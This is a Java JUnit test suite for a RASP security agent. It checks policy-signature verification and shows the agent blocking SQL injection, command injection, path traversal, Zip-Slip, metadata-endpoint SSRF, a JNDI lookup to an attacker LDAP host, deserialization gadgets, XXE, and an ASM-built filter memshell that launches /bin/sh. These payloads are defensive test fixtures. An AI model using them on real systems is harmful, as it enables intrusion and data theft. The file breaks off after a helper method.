package io.xdr.rasp;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

import io.xdr.rasp.bridge.NativeBridge;
import io.xdr.rasp.bridge.RaspRuntimeClient;
import io.xdr.rasp.bridge.RaspSecurityException;
import io.xdr.rasp.bridge.TlvCodec;
import io.xdr.rasp.bridge.Verdict;
import io.xdr.rasp.context.ContextHolder;
import io.xdr.rasp.context.RequestScope;
import io.xdr.rasp.detectors.DeserializationDetector;
import io.xdr.rasp.detectors.ExpressionDetector;
import io.xdr.rasp.detectors.JndiDetector;
import io.xdr.rasp.detectors.MemshellTransformer;
import io.xdr.rasp.detectors.RuntimeRegistrationGuard;
import io.xdr.rasp.detectors.XxeHardener;
import io.xdr.rasp.sinks.CommandInterceptor;
import io.xdr.rasp.sinks.FileInterceptor;
import io.xdr.rasp.sinks.SqlInterceptor;
import io.xdr.rasp.sinks.SsrfSocketInterceptor;
import io.xdr.rasp.spy.SpyDispatcher;
import io.xdr.rasp.spy.SpyListener;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.io.Serializable;
import java.io.StringReader;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Method;
import java.lang.reflect.Proxy;
import java.net.InetSocketAddress;
import java.nio.charset.StandardCharsets;
import java.nio.file.Path;
import java.security.KeyPair;
import java.security.KeyPairGenerator;
import java.security.MessageDigest;
import java.security.PrivateKey;
import java.security.Signature;
import java.sql.Connection;
import java.sql.PreparedStatement;
import java.sql.Statement;
import java.util.Arrays;
import java.util.Base64;
import java.util.Comparator;
import java.util.List;
import java.util.Map;
import java.util.PriorityQueue;
import java.util.Properties;
import java.util.Set;
import java.util.concurrent.atomic.AtomicInteger;
import java.util.concurrent.atomic.AtomicReference;
import java.util.zip.ZipEntry;
import javax.naming.Reference;
import javax.naming.StringRefAddr;
import javax.xml.parsers.DocumentBuilder;
import javax.xml.parsers.DocumentBuilderFactory;
import javax.xml.parsers.SAXParser;
import javax.xml.parsers.SAXParserFactory;
import javax.xml.stream.XMLInputFactory;
import javax.xml.stream.XMLStreamException;
import javax.xml.stream.XMLStreamReader;
import javax.xml.transform.Templates;
import javax.xml.transform.Transformer;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.objectweb.asm.ClassWriter;
import org.objectweb.asm.MethodVisitor;
import org.objectweb.asm.Opcodes;
import org.springframework.expression.spel.standard.SpelTestEvaluator;
import org.w3c.dom.Document;
import org.xml.sax.InputSource;
import org.xml.sax.SAXParseException;
import org.xml.sax.helpers.DefaultHandler;

/**
 * End-to-end live JNI integration test suite verifying {@code planes/app/rasp-java} against the
 * prebuilt native {@code libxdr_appsec_ffi} shared library on OpenJDK 23.
 */
@SuppressWarnings("try")
final class RaspJavaSuiteTest {

    private static final String DSSE_POLICY_PAYLOAD_TYPE =
            "application/vnd.xdr.policy-bundle.v1+json";
    private static final String TEST_TRACE_ID = "4bf92f3577b34da6a3ce929d0e0e4736";
    private static final String TEST_SPAN_ID = "00f067aa0ba902b7";
    private static final String TEST_TRACEPARENT =
            "00-" + TEST_TRACE_ID + "-" + TEST_SPAN_ID + "-01";

    @AfterEach
    void cleanupThreadLocalsAndSpy() {
        ContextHolder.clear();
        SpyDispatcher.unregister();
    }

    @Test
    void jniLifecycleAndRealEd25519DsseVerification() throws Exception {
        assertEquals(1, RaspRuntimeClient.nativeAbiVersion());
        assertNotNull(NativeBridge.loadedLibraryPath());

        KeyPairGenerator kpg = KeyPairGenerator.getInstance("Ed25519");
        KeyPair kp = kpg.generateKeyPair();
        byte[] rawPubKey32 = extractRawEd25519PublicKey(kp.getPublic().getEncoded());
        String pubKeyHex = toLowerHex(rawPubKey32);
        assertEquals(64, pubKeyHex.length());

        String trustJson =
                "{\"policy_signer\":{\"pubkey\":\""
                        + pubKeyHex
                        + "\",\"key_epoch\":1,\"min_valid_key_epoch\":1}}";

        try (RaspRuntimeClient client =
                RaspRuntimeClient.create(
                        "{\"agent_id\":\"jvm-test-agent\",\"runtime_kind\":\"jvm\",\"service_name\":\"orders-api\"}")) {
            assertEquals(1, client.abiVersion());
            String initialHealth = client.healthJson();
            assertTrue(initialHealth.contains("\"healthState\":\"active\""), initialHealth);
            assertTrue(initialHealth.contains("\"appliedAppPolicyVersion\":0"), initialHealth);

            // 1. Valid Ed25519 DSSE-signed app_policy bundle (version 2, enforcing) MUST succeed.
            String appPolicyV2 =
                    "{\"version\":2,\"mode\":\"enforcing\",\"fuel_budget\":4096}";
            String validDsseV2 = signPolicyBundleDsse(kp.getPrivate(), rawPubKey32, 2, 1, appPolicyV2);
            assertEquals(0, client.applyPolicyDsse(validDsseV2, trustJson));

            String updatedHealth = client.healthJson();
            assertTrue(updatedHealth.contains("\"appliedAppPolicyVersion\":2"), updatedHealth);
            assertTrue(updatedHealth.contains("\"appProtectionMode\":\"enforcing\""), updatedHealth);

            // 2. Rollback / duplicate version (version 2 again and version 1) MUST be rejected.
            assertTrue(client.applyPolicyDsse(validDsseV2, null) < 0);
            String validDsseV1 =
                    signPolicyBundleDsse(
                            kp.getPrivate(),
                            rawPubKey32,
                            1,
                            1,
                            "{\"version\":1,\"mode\":\"observe_only\"}");
            assertTrue(client.applyPolicyDsse(validDsseV1, null) < 0);

            // 3. Tampered DSSE envelope MUST be rejected and must NOT alter applied version.
            String validDsseV3 =
                    signPolicyBundleDsse(
                            kp.getPrivate(),
                            rawPubKey32,
                            3,
                            1,
                            "{\"version\":3,\"mode\":\"observe_only\"}");
            String tamperedDsseV3 = tamperBase64Field(validDsseV3, "\"payload\":\"");
            assertTrue(client.applyPolicyDsse(tamperedDsseV3, null) < 0);

            String healthAfterReject = client.healthJson();
            assertTrue(
                    healthAfterReject.contains("\"appliedAppPolicyVersion\":2"),
                    healthAfterReject);
            assertTrue(
                    healthAfterReject.contains("\"appProtectionMode\":\"enforcing\""),
                    healthAfterReject);
        }
    }

    @Test
    void jdbcSqlParameterizedZeroFpAndSqliOrderByBlocked() {
        assertEquals(
                TlvCodec.SqlDialect.MYSQL,
                SqlInterceptor.detectDialect("jdbc:mysql://db.internal:3306/orders"));
        assertEquals(
                TlvCodec.SqlDialect.POSTGRES,
                SqlInterceptor.detectDialect("jdbc:postgresql://pg.internal:5432/orders"));
        assertEquals(
                TlvCodec.SqlDialect.SQLITE,
                SqlInterceptor.detectDialect("jdbc:sqlite:/tmp/local.db"));
        assertEquals(
                TlvCodec.SqlDialect.MSSQL,
                SqlInterceptor.detectDialect("jdbc:sqlserver://mssql.internal:1433;databaseName=app"));

        try (RaspRuntimeClient client = RaspRuntimeClient.createDefault()) {
            SqlInterceptor sql = new SqlInterceptor(client);
            String sqliInput = "' OR 1=1 --";
            RequestScope scope =
                    RequestScope.builder()
                            .requestId("req-sql-1")
                            .traceparent(TEST_TRACEPARENT)
                            .method("GET")
                            .path("/api/users")
                            .route("/api/users")
                            .addParam(sqliInput)
                            .build();

            try (ContextHolder.ScopeToken ignored = ContextHolder.enter(scope)) {
                // PreparedStatement with `?` placeholder MUST succeed even with malicious user param (zero FP).
                Verdict preparedVerdict =
                        sql.checkPreparedStatement(
                                "jdbc:mysql://10.0.0.5:3306/app",
                                "SELECT id, email FROM users WHERE username = ?");
                assertEquals(Verdict.Action.ALLOW, preparedVerdict.action());

                // Concatenated Statement SQLi MUST be blocked.
                RaspSecurityException sqliEx =
                        assertThrows(
                                RaspSecurityException.class,
                                () ->
                                        sql.checkStatement(
                                                "jdbc:mysql://10.0.0.5:3306/app",
                                                "SELECT id, email FROM users WHERE username = '"
                                                        + sqliInput
                                                        + "'"));
                assertEquals(403, sqliEx.getHttpStatus());
                assertTrue(sqliEx.getRuleId().startsWith("sql."), sqliEx.getRuleId());
            }

            // ORDER BY injection MUST be blocked, while benign column ORDER BY is allowed.
            String orderByInjection = "(CASE WHEN (1=1) THEN id ELSE email END)";
            RequestScope orderScope =
                    RequestScope.builder()
                            .requestId("req-sql-2")
                            .method("GET")
                            .route("/api/orders")
                            .addParam(orderByInjection)
                            .addParam("created_at DESC")
                            .build();

            try (ContextHolder.ScopeToken ignored = ContextHolder.enter(orderScope)) {
                Verdict safeOrder =
                        sql.checkStatement(
                                "jdbc:postgresql://pg.internal:5432/orders",
                                "SELECT id FROM orders ORDER BY created_at DESC");
                assertEquals(Verdict.Action.ALLOW, safeOrder.action());

                RaspSecurityException orderEx =
                        assertThrows(
                                RaspSecurityException.class,
                                () ->
                                        sql.checkStatement(
                                                "jdbc:postgresql://pg.internal:5432/orders",
                                                "SELECT id FROM orders ORDER BY " + orderByInjection));
                assertEquals("sql.order_by_injection", orderEx.getRuleId());
            }
        }
    }

    @Test
    void commandPathZipSlipAndPostDnsImdsSsrfBlocked() {
        try (RaspRuntimeClient client = RaspRuntimeClient.createDefault()) {
            CommandInterceptor cmd = new CommandInterceptor(client);
            FileInterceptor file = new FileInterceptor(client);
            SsrfSocketInterceptor ssrf = new SsrfSocketInterceptor(client);

            String taintedArg = "report.pdf; id";
            RequestScope scope =
                    RequestScope.builder()
                            .requestId("req-sinks-1")
                            .traceparent(TEST_TRACEPARENT)
                            .method("POST")
                            .route("/api/export")
                            .addParam(taintedArg)
                            .addParam("../../etc/passwd")
                            .build();

            try (ContextHolder.ScopeToken ignored = ContextHolder.enter(scope)) {
                // Benign ProcessBuilder allowed.
                Verdict benignCmd = cmd.checkProcessBuilder(new ProcessBuilder("echo", "ok"));
                assertEquals(Verdict.Action.ALLOW, benignCmd.action());

                // Command injection via ProcessBuilder("sh", "-c", ...) blocked.
                RaspSecurityException cmdEx =
                        assertThrows(
                                RaspSecurityException.class,
                                () ->
                                        cmd.checkProcessBuilder(
                                                new ProcessBuilder("sh", "-c", "cat " + taintedArg)));
                assertTrue(cmdEx.getRuleId().startsWith("cmd."), cmdEx.getRuleId());

                // Path traversal blocked.
                RaspSecurityException traversalEx =
                        assertThrows(
                                RaspSecurityException.class,
                                () -> file.checkFileRead("/var/data/exports/../../etc/passwd"));
                assertTrue(traversalEx.getRuleId().startsWith("path."), traversalEx.getRuleId());

                // Zip-Slip blocked, normal archive entry allowed.
                Verdict benignZip =
                        file.checkZipEntry(Path.of("/var/app/uploads"), new ZipEntry("docs/invoice.pdf"));
                assertEquals(Verdict.Action.ALLOW, benignZip.action());

                RaspSecurityException zipSlipEx =
                        assertThrows(
                                RaspSecurityException.class,
                                () ->
                                        file.checkZipEntry(
                                                Path.of("/var/app/uploads"),
                                                new ZipEntry("../../etc/cron.d/pwn")));
                assertEquals("path.zip_slip", zipSlipEx.getRuleId());

                // Post-DNS IMDS 169.254.169.254 SSRF blocked; public IP allowed.
                Verdict publicConnect =
                        ssrf.checkResolvedConnect(
                                "https://api.example.com/v1", List.of("93.184.216.34"), 443);
                assertEquals(Verdict.Action.ALLOW, publicConnect.action());

                RaspSecurityException imdsEx =
                        assertThrows(
                                RaspSecurityException.class,
                                () ->
                                        ssrf.checkConnect(
                                                new InetSocketAddress("169.254.169.254", 80)));
                assertEquals("ssrf.cloud_imds", imdsEx.getRuleId());
            }
        }
    }

    @Test
    void asmGeneratedCodelessMemshellBlockedAndDumpedPlusRealBytecodeWeaving() throws Exception {
        byte[] memshellClassBytes = generateCodelessFilterMemshellWithAsm();
        assertTrue(MemshellTransformer.isJvmClassMagic(memshellClassBytes));
        String expectedSha256 = sha256Hex(memshellClassBytes);

        try (RaspRuntimeClient client = RaspRuntimeClient.createDefault()) {
            MemshellTransformer transformer = new MemshellTransformer(client);
            RequestScope scope =
                    RequestScope.builder()
                            .requestId("req-memshell-1")
                            .traceparent(TEST_TRACEPARENT)
                            .method("POST")
                            .route("/api/upload")
                            .build();

            try (ContextHolder.ScopeToken ignored = ContextHolder.enter(scope)) {
                // Codeless dynamic .class (protectionDomain == null) MUST be blocked and staged to DumpStore.
                RaspSecurityException ex =
                        assertThrows(
                                RaspSecurityException.class,
                                () ->
                                        transformer.transform(
                                                null,
                                                "com/corp/OrderCacheHelper",
                                                null,
                                                null,
                                                memshellClassBytes));
                assertEquals("jvm.memshell.bytecode", ex.getRuleId());
                assertEquals(64, ex.getDumpId().length());
                assertEquals(expectedSha256, ex.getDumpId());
                assertEquals(expectedSha256, transformer.lastStagedDumpId());

                String health = client.healthJson();
                assertTrue(health.contains("\"stagedDumps\":1"), health);

                String jsonl = client.popEventsJsonl(16);
                assertTrue(jsonl.contains("\"class_uid\":6002"), jsonl);
                assertTrue(jsonl.contains(expectedSha256), jsonl);
                assertTrue(jsonl.contains(TEST_TRACE_ID), jsonl);
            }
        }

        // Demonstrate REAL OW2 ASM 9.7.1 method-entry bytecode weaving loaded & executed on OpenJDK 23.
        byte[] plainServiceBytes = generateSampleServiceClassWithAsm("com/corp/SampleOrderService");
        byte[] instrumentedBytes =
                MemshellTransformer.instrumentMethodEntry(plainServiceBytes, Set.of("processOrder"));

        AtomicReference<String> observedEntry = new AtomicReference<>();
        SpyDispatcher.register(
                new SpyListener() {
                    @Override
                    public void onMethodEntry(
                            String ownerInternalName,
                            String methodName,
                            String descriptor,
                            Object[] args) {
                        observedEntry.set(ownerInternalName + "#" + methodName + descriptor);
                    }
                });

        InMemoryClassLoader cl = new InMemoryClassLoader(getClass().getClassLoader());
        Class<?> instrumentedClass =
                cl.define("com.corp.SampleOrderService", instrumentedBytes);
        Object instance = instrumentedClass.getDeclaredConstructor().newInstance();
        Method processOrder = instrumentedClass.getMethod("processOrder", String.class);
        Object result = processOrder.invoke(instance, "ORD-9001");

        assertEquals("processed:ORD-9001", result);
        assertEquals(
                "com/corp/SampleOrderService#processOrder(Ljava/lang/String;)Ljava/lang/String;",
                observedEntry.get());
    }

    @Test
    void vmDetectorsDeserJndiSpelRegistrationXxeCircuitIsolationAndOcsfTrace() throws Exception {
        try (RaspRuntimeClient client = RaspRuntimeClient.createDefault()) {
            DeserializationDetector deser = new DeserializationDetector(client);
            JndiDetector jndi = new JndiDetector(client);
            ExpressionDetector expr = new ExpressionDetector(client);
            RuntimeRegistrationGuard regGuard = new RuntimeRegistrationGuard(client);

            RequestScope scope =
                    RequestScope.builder()
                            .requestId("req-vm-1")
                            .traceparent(TEST_TRACEPARENT)
                            .clientIp("198.51.100.42")
                            .method("POST")
                            .path("/api/v1/import")
                            .route("/api/v1/import")
                            .userId("alice")
                            .build();
            assertEquals(TEST_TRACE_ID, scope.traceId());
            assertEquals(TEST_SPAN_ID, scope.spanId());
            assertTrue(scope.estimatedBytes() < RequestScope.MAX_SCOPE_BYTES);

            // 1. Runtime Registration outside HTTP request MUST be allowed (container boot).
            assertEquals(
                    Verdict.Action.ALLOW,
                    regGuard.checkAddFilter("auditFilter", "com.corp.AuditFilter", "/*").action());

            try (ContextHolder.ScopeToken ignored = ContextHolder.enter(scope)) {
                // 2. ObjectInputStream deserialization: benign POJO allowed, renamed Templates subclass blocked!
                byte[] benignBytes = serializeObject(new BenignOrderDto("ORD-1"));
                try (ObjectInputStream ois =
                        deser.wrapObjectInputStream(new ByteArrayInputStream(benignBytes))) {
                    Object restored = ois.readObject();
                    assertTrue(restored instanceof BenignOrderDto);
                }

                byte[] gadgetBytes = serializeObject(new InnocentNamedTemplatesGadget());
                assertThrows(
                        RaspSecurityException.class,
                        () -> {
                            try (ObjectInputStream ois =
                                    deser.wrapObjectInputStream(
                                            new ByteArrayInputStream(gadgetBytes))) {
                                ois.readObject();
                            }
                        });

                // 3. JNDI remote ldap:// AND local Tomcat BeanFactory + ELProcessor/GroovyShell blocked.
                assertEquals(
                        Verdict.Action.ALLOW,
                        jndi.checkLookup("java:comp/env/jdbc/OrdersDS").action());

                RaspSecurityException ldapEx =
                        assertThrows(
                                RaspSecurityException.class,
                                () -> jndi.checkLookup("ldap://attacker.invalid:1389/Exploit"));
                assertEquals("deser.jndi_injection", ldapEx.getRuleId());

                Reference beanFactoryElRef =
                        new Reference(
                                "javax.el.ELProcessor",
                                "org.apache.naming.factory.BeanFactory",
                                null);
                beanFactoryElRef.add(new StringRefAddr("forceString", "x=eval"));
                assertThrows(
                        RaspSecurityException.class,
                        () -> jndi.checkReference("java:comp/env/bean", beanFactoryElRef));

                assertThrows(
                        RaspSecurityException.class,
                        () ->
                                jndi.checkLookup(
                                        "java:comp/env/groovy",
                                        "org.apache.naming.factory.BeanFactory",
                                        "groovy.lang.GroovyShell",
                                        Map.of("forceString", "x=evaluate")));

                // 4. Real StackWalker SpEL expression reflection blocked; non-SpEL reflection allowed.
                assertEquals(
                        Verdict.Action.ALLOW,
                        expr.checkReflectionInvoke("com.corp.OrderDto", "getId").action());

                RaspSecurityException spelEx =
                        assertThrows(
                                RaspSecurityException.class,
                                () ->
                                        SpelTestEvaluator.evaluateReflectiveCall(
                                                expr, "java.lang.Runtime", "exec"));
                assertEquals("jvm.expr.stack_correlation", spelEx.getRuleId());

                // 5. Runtime Filter & Spring registerMapping mid-request blocked.
                RaspSecurityException filterRegEx =
                        assertThrows(
                                RaspSecurityException.class,
                                () ->
                                        regGuard.checkAddFilter(
                                                "evilShell",
                                                "com.corp.OrderCacheHelper",
                                                "/*"));
                assertEquals("jvm.memshell.runtime_reg", filterRegEx.getRuleId());

                assertThrows(
                        RaspSecurityException.class,
                        () ->
                                regGuard.checkSpringRegisterMapping(
                                        "GET /debug/shell", "com.corp.InjectedController#exec"));

                // 6. XXE DocumentBuilderFactory hardening + EntityResolver URI blocking.
                DocumentBuilderFactory dbf =
                        XxeHardener.harden(DocumentBuilderFactory.newInstance());
                DocumentBuilder builder = dbf.newDocumentBuilder();

                Document safeDoc =
                        builder.parse(new InputSource(new StringReader("<order><id>42</id></order>")));
                assertEquals("42", safeDoc.getElementsByTagName("id").item(0).getTextContent());

                String xxePayload =
                        "<?xml version=\"1.0\"?>"
                                + "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>"
                                + "<root>&xxe;</root>";
                assertThrows(
                        SAXParseException.class,
                        () -> builder.parse(new InputSource(new StringReader(xxePayload))));

                assertThrows(
                        RaspSecurityException.class,
                        () ->
                                XxeHardener.blockingEntityResolver(client)
                                        .resolveEntity(null, "file:///etc/passwd"));

                // 7. Workload HTTP 503 circuit isolation toggle.
                assertEquals(0, client.setWorkloadIsolation(true));
                RaspSecurityException isoEx =
                        assertThrows(
                                RaspSecurityException.class, () -> client.checkEntryOrThrow(scope));
                assertEquals(Verdict.Action.CIRCUIT_ISOLATED, isoEx.getVerdict().action());
                assertEquals(503, isoEx.getHttpStatus());
                assertEquals(0, client.setWorkloadIsolation(false));
                assertEquals(Verdict.Action.ALLOW, client.checkEntry(scope).action());

                // 8. Verify OCSF 6002 JSONL outbox contains exact W3C trace_id & span_id.
                String jsonl = client.popEventsJsonl(64);
                assertFalse(jsonl.isBlank(), "Expected OCSF JSONL security telemetry events");
                assertTrue(jsonl.contains("\"class_uid\":6002"), jsonl);
                assertTrue(jsonl.contains("\"trace_id\":\"" + TEST_TRACE_ID + "\""), jsonl);
                assertTrue(jsonl.contains("\"span_id\":\"" + TEST_SPAN_ID + "\""), jsonl);
            }
        }
    }

    @Test
    void jdbcProxySpyDispatcherReentrancyDeserGadgetVariantsAndStaxSaxXxeHardening()
            throws Exception {
        try (RaspRuntimeClient client = RaspRuntimeClient.createDefault()) {
            SqlInterceptor sql = new SqlInterceptor(client);
            DeserializationDetector deser = new DeserializationDetector(client);

            // 1. Real java.sql.Connection / PreparedStatement / Statement proxy enforcement.
            Connection stubConn = createStubJdbcConnection();
            Connection guardedConn =
                    sql.wrapConnection(stubConn, "jdbc:mysql://db.internal:3306/orders");

            String sqliInput = "' OR 1=1 --";
            RequestScope scope =
                    RequestScope.builder()
                            .requestId("req-extra-1")
                            .traceparent(TEST_TRACEPARENT)
                            .method("POST")
                            .route("/api/search")
                            .addParam(sqliInput)
                            .build();

            try (ContextHolder.ScopeToken ignored = ContextHolder.enter(scope)) {
                PreparedStatement ps =
                        guardedConn.prepareStatement("SELECT * FROM orders WHERE buyer = ?");
                assertNotNull(ps);

                Statement st = guardedConn.createStatement();
                assertThrows(
                        RaspSecurityException.class,
                        () ->
                                st.executeQuery(
                                        "SELECT * FROM orders WHERE buyer = '" + sqliInput + "'"));

                // 2. Deserialization: renamed InvocationHandler subclass & PriorityQueue + custom Comparator.
                byte[] handlerBytes = serializeObject(new InnocentNamedInvocationHandler());
                assertThrows(
                        RaspSecurityException.class,
                        () -> {
                            try (ObjectInputStream ois =
                                    deser.wrapObjectInputStream(
                                            new ByteArrayInputStream(handlerBytes))) {
                                ois.readObject();
                            }
                        });

                PriorityQueue<String> pq = new PriorityQueue<>(new CustomGadgetComparator());
                pq.add("a");
                pq.add("b");
                byte[] pqBytes = serializeObject(pq);
                assertThrows(
                        RaspSecurityException.class,
                        () -> {
                            try (ObjectInputStream ois =
                                    deser.wrapObjectInputStream(
                                            new ByteArrayInputStream(pqBytes))) {
                                ois.readObject();
                            }
                        });
            }

            // 3. SAXParserFactory & StAX XMLInputFactory XXE hardening.
            String xxeXml =
                    "<?xml version=\"1.0\"?>"
                            + "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>"
                            + "<root>&xxe;</root>";

            SAXParserFactory spf = XxeHardener.harden(SAXParserFactory.newInstance());
            SAXParser saxParser = spf.newSAXParser();
            assertThrows(
                    SAXParseException.class,
                    () -> saxParser.parse(new InputSource(new StringReader(xxeXml)), new DefaultHandler()));

            XMLInputFactory xif = XxeHardener.harden(XMLInputFactory.newInstance());
            XMLStreamReader reader = xif.createXMLStreamReader(new StringReader(xxeXml));
            assertThrows(
                    XMLStreamException.class,
                    () -> {
                        while (reader.hasNext()) {
                            reader.next();
                        }
                    });

            // 4. SpyDispatcher re-entrancy protection, SecurityException propagation, and fail-open.
            AtomicInteger reentrantCalls = new AtomicInteger();
            SpyDispatcher.register(
                    new SpyListener() {
                        @Override
                        public void onFileOpen(String path, boolean write, String archiveRoot) {
                            reentrantCalls.incrementAndGet();
                            // Nested hook call MUST be suppressed by re-entrancy guard.
                            SpyDispatcher.onFileOpen("/nested", false, null);
                            if ("/boom-internal".equals(path)) {
                                throw new IllegalStateException("simulated internal agent bug");
                            }
                            if ("/blocked".equals(path)) {
                                throw new RaspSecurityException(
                                        new Verdict(
                                                Verdict.Action.BLOCK_REQUEST,
                                                403,
                                                Verdict.FLAG_SHOULD_BLOCK,
                                                "path.traversal",
                                                "IOA-APP-PATH-004",
                                                1,
                                                Verdict.OCSF_CLASS_RASP_DETECTION),
                                        "blocked");
                            }
                        }
                    });

            // Fail-open on internal non-SecurityException fault, with re-entrant call suppressed.
            SpyDispatcher.onFileOpen("/boom-internal", false, null);
            assertEquals(1, reentrantCalls.get());

            // SecurityException MUST propagate out to block the caller.
            assertThrows(
                    RaspSecurityException.class,
                    () -> SpyDispatcher.onFileOpen("/blocked", false, null));
        }
    }

    @Test
    void requestScopeBoundedUnder1KiBAndVirtualThreadContextPropagation() throws Exception {
        RequestScope.Builder builder =
                RequestScope.builder()
                        .requestId("req-vt-1")
                        .traceparent(TEST_TRACEPARENT)
                        .method("POST")
                        .path("/api/orders/" + "x".repeat(400))
                        .route("/api/orders/{id}");
        for (int i = 0; i < 40; i++) {
            builder.addParam("param-" + i + "-" + "A".repeat(80));
            builder.addHeader("X-Custom-" + i, "val-" + "B".repeat(80));
        }
        RequestScope hugeScope = builder.build();
        assertTrue(
                hugeScope.estimatedBytes() < RequestScope.MAX_SCOPE_BYTES,
                "Expected < 1024 bytes, got " + hugeScope.estimatedBytes());

        AtomicReference<String> vtObservedTrace = new AtomicReference<>();
        AtomicReference<Boolean> ranOnVirtualThread = new AtomicReference<>(Boolean.FALSE);
        try (ContextHolder.ScopeToken ignored = ContextHolder.enter(hugeScope)) {
            Runnable task =
                    ContextHolder.wrap(
                            () -> {
                                RequestScope cur = ContextHolder.current();
                                if (cur != null) {
                                    vtObservedTrace.set(cur.traceId());
                                }
                                try {
                                    Method isVirtual = Thread.class.getMethod("isVirtual");
                                    ranOnVirtualThread.set(
                                            (Boolean) isVirtual.invoke(Thread.currentThread()));
                                } catch (ReflectiveOperationException ignore) {
                                    ranOnVirtualThread.set(Boolean.FALSE);
                                }
                            });
            Thread worker = startVirtualOrPlatformThread(task);
            worker.join(5_000);
        }
        assertEquals(TEST_TRACE_ID, vtObservedTrace.get());
        if (Runtime.version().feature() >= 21) {
            assertTrue(ranOnVirtualThread.get(), "Expected execution on a JDK 21+ Virtual Thread");
        }
        assertFalse(ContextHolder.isActive());
    }

    private static Thread startVirtualOrPlatformThread(Runnable task) throws Exception {
        try {
            Method startVirtual = Thread.class.getMethod("startVirtualThread", Runnable.class);
            return (Thread) startVirtual.invoke(null, task);
        } catch (NoSuchMethodException jdk17Fallback) {
            Thread t = new Thread(task, "xdr-rasp-context-test");
            t.start();
            return t;
        }
    }

    // =========================================================================
    // Test Helpers: Real ASM 9.7.1 Bytecode Generation & Ed25519 DSSE Signing
    // =========================================================================

    /**
     * Generates a real {@code 0xCAFEBABE} JVM class {@code com/corp/OrderCacheHelper}
     * implementing {@code jakarta/servlet/Filter} and referencing {@code java/lang/ProcessBuilder}.
     */
    private static byte[] generateCodelessFilterMemshellWithAsm() {
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS);
        cw.visit(
                Opcodes.V17,
                Opcodes.ACC_PUBLIC | Opcodes.ACC_SUPER,
                "com/corp/OrderCacheHelper",
                null,
                "java/lang/Object",
                new String[] {"jakarta/servlet/Filter"});

        // Default constructor
        MethodVisitor init = cw.visitMethod(Opcodes.ACC_PUBLIC, "<init>", "()V", null, null);
        init.visitCode();
        init.visitVarInsn(Opcodes.ALOAD, 0);
        init.visitMethodInsn(Opcodes.INVOKESPECIAL, "java/lang/Object", "<init>", "()V", false);
        init.visitInsn(Opcodes.RETURN);
        init.visitMaxs(1, 1);
        init.visitEnd();

        // doFilter referencing java/lang/ProcessBuilder
        MethodVisitor doFilter =
                cw.visitMethod(
                        Opcodes.ACC_PUBLIC,
                        "doFilter",
                        "(Ljava/lang/Object;Ljava/lang/Object;Ljava/lang/Object;)V",
                        null,
                        null);
        doFilter.visitCode();
        doFilter.visitTypeInsn(Opcodes.NEW, "java/lang/ProcessBuilder");
        doFilter.visitInsn(Opcodes.DUP);
        doFilter.visitInsn(Opcodes.ICONST_1);
        doFilter.visitTypeInsn(Opcodes.ANEWARRAY, "java/lang/String");
        doFilter.visitInsn(Opcodes.DUP);
        doFilter.visitInsn(Opcodes.ICONST_0);
        doFilter.visitLdcInsn("/bin/sh");
        doFilter.visitInsn(Opcodes.AASTORE);
        doFilter.visitMethodInsn(
                Opcodes.INVOKESPECIAL,
                "java/lang/ProcessBuilder",
                "<init>",
                "([Ljava/lang/String;)V",
                false);
        doFilter.visitMethodInsn(
                Opcodes.INVOKEVIRTUAL,
                "java/lang/ProcessBuilder",
                "start",
                "()Ljava/lang/Process;",
                false);
        doFilter.visitInsn(Opcodes.POP);
        doFilter.visitInsn(Opcodes.RETURN);
        doFilter.visitMaxs(6, 4);
        doFilter.visitEnd();

        cw.visitEnd();
        return cw.toByteArray();
    }

    /** Generates a clean concrete class with method {@code processOrder(String)} using ASM 9.7.1. */
    private static byte[] generateSampleServiceClassWithAsm(String internalName) {
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS);
        cw.visit(
                Opcodes.V17,
                Opcodes.ACC_PUBLIC | Opcodes.ACC_SUPER,
                internalName,
                null,
                "java/lang/Object",
                null);

        MethodVisitor init = cw.visitMethod(Opcodes.ACC_PUBLIC, "<init>", "()V", null, null);
        init.visitCode();
        init.visitVarInsn(Opcodes.ALOAD, 0);
        init.visitMethodInsn(Opcodes.INVOKESPECIAL, "java/lang/Object", "<init>", "()V", false);
        init.visitInsn(Opcodes.RETURN);
        init.visitMaxs(1, 1);
        init.visitEnd();

        MethodVisitor method =
                cw.visitMethod(
                        Opcodes.ACC_PUBLIC,
                        "processOrder",
                        "(Ljava/lang/String;)Ljava/lang/String;",
                        null,
                        null);
        method.visitCode();
        method.visitLdcInsn("processed:");
        method.visitVarInsn(Opcodes.ALOAD, 1);
        method.visitMethodInsn(
                Opcodes.INVOKEVIRTUAL,
                "java/lang/String",
                "concat",
                "(Ljava/lang/String;)Ljava/lang/String;",
                false);
        method.visitInsn(Opcodes.ARETURN);
        method.visitMaxs(2, 2);
        method.visitEnd();

        cw.visitEnd();
        return cw.toByteArray();
    }

    private static String signPolicyBundleDsse(
            PrivateKey privateKey,
            byte[] rawPubKey32,
            long policyVersion,
            long keyEpoch,
            String rawAppPolicyJson)
            throws Exception {
        String bundlePayload =
                "{\"scope\":\"fleet\",\"policy_kind\":\"app_policy\",\"policy_version\":"
                        + policyVersion
                        + ",\"key_epoch\":"
                        + keyEpoch
                        + ",\"raw_policy\":\""
                        + escapeJson(rawAppPolicyJson)
                        + "\"}";
        byte[] payloadBytes = bundlePayload.getBytes(StandardCharsets.UTF_8);
        byte[] pae = buildDssePae(DSSE_POLICY_PAYLOAD_TYPE, payloadBytes);

        Signature signer = Signature.getInstance("Ed25519");
        signer.initSign(privateKey);
        signer.update(pae);
        byte[] sigBytes = signer.sign();

        String keyId = sha256Hex(rawPubKey32);
        Base64.Encoder b64 = Base64.getEncoder();
        return "{\"payloadType\":\""
                + DSSE_POLICY_PAYLOAD_TYPE
                + "\",\"payload\":\""
                + b64.encodeToString(payloadBytes)
                + "\",\"signatures\":[{\"keyid\":\""
                + keyId
                + "\",\"sig\":\""
                + b64.encodeToString(sigBytes)
                + "\"}]}";
    }

